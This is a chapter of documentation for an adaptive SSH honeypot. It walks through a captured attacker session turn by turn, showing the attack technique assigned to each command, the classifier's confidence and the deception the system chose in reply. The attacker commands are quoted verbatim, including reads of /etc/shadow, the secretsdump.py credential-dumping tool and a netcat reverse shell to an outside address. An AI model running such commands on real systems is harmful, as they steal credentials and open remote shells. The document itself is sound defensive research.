## Chapter 7.5 — One session, turn by turn

Everything so far has been structure. Here is the structure doing its job. The following is
a condensed version of a live session from the project's own capture — the same behaviour an
operator can watch in real time on the dashboard. Read it as a table of *what each stage
computed*, not as a transcript.

### Turn 1 — `whoami`

```
$ whoami
root
```

The pipeline decides nothing aggressive here, and the point of the turn is what it reports:

| stage | output |
|---|---|
| observation | family `execution`... no — `whoami` is identity discovery: `binary_family=coreutils`, no pipes, one argument |
| granular arm | membership spread over ~25 candidates; the top is `T1033 System Owner/User Discovery` at ~0.37 |
| semantic arm | agrees: the top cosine is also discovery-flavoured |
| verdict | technique `T1033`, tactic `Discovery`, confidence **0.371** — deliberately low |
| session belief | survivors narrow; posture still `benign` |
| planner | **explore** mode (the boundary is wide): the informative surface for discovery is `expose_system_inventory` |
| action | a fuller inventory appears in later listings — the host leans toward the attacker's demonstrated interest |
| latency | ~75 ms end to end |

The confidence is *honest*: one command genuinely does not determine a technique. A point
classifier would have printed something like 0.93; this one prints 0.37 and means it. The
dashboard shows the same fact two ways — per-command tactic (noisy) and session posture
(cumulative) — because they answer different questions.

### Turn 2 — `cat /etc/shadow`

```
$ cat /etc/shadow
cat: /etc/shadow: Permission denied
```

This is the famous one, and the whole architecture is visible in the reply:

| stage | output |
|---|---|
| observation | `binary_family=coreutils`, target `/etc/shadow`, no pipes |
| semantic arm | top candidate `T1003.008 /etc/passwd and /etc/shadow` — **the coarse attributes cannot see the target; the semantic channel can** |
| verdict | tactic `Credential Access`, confidence **0.758** — still uncertain (one command, boundary wide) |
| planner | explore mode, information-gain objective — but revealing crackable hashes *now* would be the file share or credential store; the gain-maximising move is to **not reveal yet** and keep the ambiguity live |
| reply | `Permission denied` — the deny half of deny-then-lure |

### Turn 3 — `secretsdump.py`

```
$ secretsdump.py
(... credential-store surface materialises ...)
```

The name alone is the tell: a known credential-dumping tool. The semantic arm ranks
`T1003.004 LSA Secrets`; the fused verdict confirms credential access; the session belief —
which *accumulates*, so this turn is read together with turn 2, not instead of it — now has a
collapsing survivor set. The planner flips toward **exploit**: the session has committed.

### Turn 4 — `cat /etc/shadow` (the same command as turn 2)

```
$ cat /etc/shadow
root:$6$demo$synthetic-hash-not-usable:...
# rotation: disabled by ops on 2026-09-14 (simulated)
```

**The same command, a different answer.** That difference is the honeypot working: the
decision changed because the *session's* belief changed, not because the command did.
Stock Cowrie, answering as a pure function of the command string, emits the same bytes in
both contexts — which is exactly the A/B measurement Round 4 tried and Round 5 formalises.

### Turn 5 — `nc -e /bin/sh 10.0.4.8 4444`

```
$ nc -e /bin/sh 10.0.4.8 4444
(... a network path is offered ...)
```

`mode=exploit`, technique `T1059.004 Unix Shell`, action `offer_network_path`. The posture
by now is `malicious` (worst-thing-seen, never an average — thirty `ls` commands will not
dilute it back down). In the closed loop, the deception is applied on 10 of 10 turns of the
canonical session like this one, seven tactics and six surfaces exercised.

### What to take from the walkthrough

1. **The reply is a function of (command, belief).** Two of the four turns are literally the
   same command with different beliefs and different answers.
2. **The neural arms see what the symbolic attributes cannot.** The nine condition
   attributes read the *shape* of a command; the target — `/etc/shadow` — is invisible to
   them. Without the semantic arm, `cat /etc/shadow` classifies as password-policy
   discovery.
3. **Confidence is a report, not a decoration.** 0.37, 0.758, and the exploit threshold are
   all load-bearing for the planner's mode.
4. **The session is the unit of reasoning.** A per-command client (the exec path) sees none
   of this — which is why every engagement brief now holds one session.
